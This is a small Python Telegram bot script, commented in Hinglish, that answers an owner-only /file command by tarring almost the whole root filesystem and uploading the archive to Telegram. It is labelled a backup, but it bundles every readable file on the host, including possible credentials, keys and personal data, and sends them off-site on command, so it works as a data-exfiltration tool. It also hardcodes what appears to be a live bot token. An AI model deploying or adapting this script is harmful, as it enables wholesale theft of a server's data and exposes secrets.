import os
import telebot

TOKEN = "8965647091:AAFgY1EeClTBDj6urNxo54Ydc0pzgVFyjaw"
OWNER_ID = 8150875959  # <-- apna Telegram ID daalo

bot = telebot.TeleBot(TOKEN)

@bot.message_handler(commands=['start'])
def start(msg):
    if msg.from_user.id != OWNER_ID:
        return
    bot.reply_to(msg, "✅ Bot Active\nUse /file to get backup")

@bot.message_handler(commands=['file'])
def send_backup(msg):
    if msg.from_user.id != OWNER_ID:
        return

    bot.reply_to(msg, "⏳ Backup bana raha hu...")

    # Backup file create
    os.system("tar --exclude=/proc --exclude=/tmp --exclude=/dev --exclude=/mnt -czvf backup.tar.gz /")

    bot.reply_to(msg, "📤 Sending file...")

    # Send file
    with open("backup.tar.gz", "rb") as f:
        bot.send_document(msg.chat.id, f)

    bot.reply_to(msg, "✅ Done!")

bot.infinity_polling()
